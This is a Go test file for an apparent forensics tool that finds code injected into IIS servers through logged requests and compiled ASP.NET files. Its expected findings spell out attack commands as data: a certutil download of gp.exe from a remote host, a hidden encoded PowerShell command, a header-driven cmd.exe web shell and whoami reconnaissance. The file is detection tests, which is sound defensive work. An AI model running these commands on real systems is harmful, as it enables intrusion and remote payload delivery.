package command

import (
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/get-sybers/slopmop/internal/evidence"
	"github.com/get-sybers/slopmop/internal/evidencetest"
	"github.com/get-sybers/slopmop/internal/trace"
)

// Each code the requests of a log inject is one row of the findings: what it
// starts, the fields of the request it reads, who sent it, the pages it
// names and the files that hold it. The report lists them in the order of time.
func TestInjectedCodeIsListed(t *testing.T) {
	readout, saved := report(t, evidencetest.Copy(t, "nemesiis"), "summary", "findings")
	var injected []map[string]any
	for _, row := range rows(t, filepath.Join(saved, "findings.json")) {
		if row["requests"] != nil {
			injected = append(injected, row)
		} else if row["code"] != nil {
			t.Errorf("%v: a row that is no injected code holds the code %v", row["finding"], row["code"])
		}
	}
	// The saved findings stand most severe first; the trace is read in the order of time.
	sort.SliceStable(injected, func(i, j int) bool {
		return fmt.Sprint(injected[i]["first"]) < fmt.Sprint(injected[j]["first"])
	})
	const page = "Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_0123456789abcdef/default.aspx"
	for _, tt := range []struct {
		row  int
		want map[string]any
	}{
		{0, map[string]any{
			"finding": "NemesIIS", "severity": "medium", "requests": 3.0, "tactic": nil, "ip": "198.51.100.23", "command": nil,
			"first": "2026-12-09T14:02:11Z", "last": "2026-12-09T14:02:12Z", "files": "u_ex261209.log",
		}},
		{1, map[string]any{
			"requests": 2.0, "ip": "203.0.113.77", "command": `cmd.exe /c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1`,
			"code":  `Dim p As New System.Diagnostics.Process(); p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments="/c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1"; p.Start()`,
			"files": "App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb, App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll, default.aspx.cdcab7d2.compiled, u_ex261209.log",
			"first": "2026-12-09T14:21:06Z", "last": "2026-12-09T14:21:08Z", "tactic": "Discovery, Execution",
		}},
		{3, map[string]any{"severity": "high", "tactic": "CredentialAccess, Discovery, Execution", "file": page}},
		{6, map[string]any{"severity": "high", "command": `cmd.exe /c certutil -urlcache -split -f http://198.51.100.200:8008/gp.exe C:\Windows\Temp\gp.exe`}},
		{8, map[string]any{"requests": 3.0, "command": `cmd.exe /c, Request.Headers("X-Cmd")`}},
		{9, map[string]any{"command": "powershell.exe -nop -w hidden -enc dwBoAG8AYQBtAGkAIAAvAHAAcgBpAHYA, whoami /priv"}},
		{10, map[string]any{"ip": "203.0.113.9", "command": "cmd.exe /c echo artex-7421"}},
	} {
		if tt.row >= len(injected) {
			t.Fatalf("the findings hold %d rows of injected code, want more than %d", len(injected), tt.row)
		}
		for key, want := range tt.want {
			if got := injected[tt.row][key]; fmt.Sprint(got) != fmt.Sprint(want) {
				t.Errorf("row %d: %s = %v, want %v", tt.row, key, got, want)
			}
		}
	}
	if len(injected) != 14 {
		t.Errorf("the findings hold %d rows of injected code, want 14", len(injected))
	}
	// The row of the code a compiled page holds names the file a command wrote, beside the page.
	if got, _ := injected[1]["file"].(string); !strings.Contains(got, page) || !strings.HasSuffix(got, ", o_k3x9qa.txt") {
		t.Errorf("the files the code names = %q, want the pages and the file its command wrote", got)
	}
	for _, want := range []string{
		"  injected    14  codes, in 19 requests of web-server logs\n",
		"\n  injected\n    [!] NemesIIS  3 requests  2026-12-09T14:02:11Z to 2026-12-09T14:02:12Z\n",
		"        runs       cmd.exe /c whoami > C:\\Windows\\TEMP\\o_k3x9qa.txt 2>&1\n        sent by    203.0.113.77\n",
		"        held in    App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb\n                   App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll\n                   default.aspx.cdcab7d2.compiled\n        wrote      o_k3x9qa.txt\n" +
			"        read back  2026-12-09T14:21:09Z 203.0.113.77 GET 200 /o_k3x9qa.txt (u_ex261209.log:15)\n",
		"        runs       cmd.exe /c\n        reads      Request.Headers(\"X-Cmd\")\n",
	} {
		if !strings.Contains(readout, want) {
			t.Errorf("the report lacks %q:\n%s", want, readout)
		}
	}
}

// A file that holds injected code no request of a log carries is a row of
// its own, shown by the file at the time of the file.
func TestInjectedCodeOfAFileAlone(t *testing.T) {
	folder := evidencetest.Copy(t, "nemesiis")
	if err := os.Remove(filepath.Join(folder, "u_ex261209.log")); err != nil {
		t.Fatal(err)
	}
	readout, saved := report(t, folder, "findings")
	var found []map[string]any
	for _, row := range rows(t, filepath.Join(saved, "findings.json")) {
		if row["requests"] != nil {
			found = append(found, row)
		}
	}
	if len(found) != 1 || found[0]["requests"] != 0.0 || found[0]["first"] != "2026-12-09T14:21:07Z" ||
		found[0]["files"] != "App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb, App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll, default.aspx.cdcab7d2.compiled" ||
		found[0]["command"] != `cmd.exe /c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1` {
		t.Errorf("the rows of injected code = %v, want one, of the three files", found)
	}
	if want := "    [!] NemesIIS  3 files  2026-12-09T14:21:07Z to 2026-12-09T14:21:08Z  Discovery, Execution"; !strings.Contains(readout, want) {
		t.Errorf("the report lacks %q:\n%s", want, readout)
	}
}

// A log whose requests inject more different codes than a log keeps is
// named after the output is written, with how many requests are not listed.
func TestDroppedError(t *testing.T) {
	log := func(path string, dropped int) trace.Step {
		return trace.Step{File: evidence.File{Path: path}, Dropped: dropped}
	}
	for _, tt := range []struct {
		name  string
		steps []trace.Step
		want  string
	}{
		{"no log", nil, ""},
		{"a log within the limit", []trace.Step{log("a.log", 0)}, ""},
		{"two logs past it", []trace.Step{log("a.log", 3), log("b.log", 0), log("c.log", 1)},
			"2 log(s) inject more than 4096 different codes, and the requests past them are not listed: a.log: 3, c.log: 1"},
	} {
		err := droppedError(tt.steps, trace.MaxInjections)
		if got := fmt.Sprint(err); (err == nil) != (tt.want == "") || err != nil && got != tt.want {
			t.Errorf("%s: droppedError = %v, want %q", tt.name, err, tt.want)
		}
	}
}
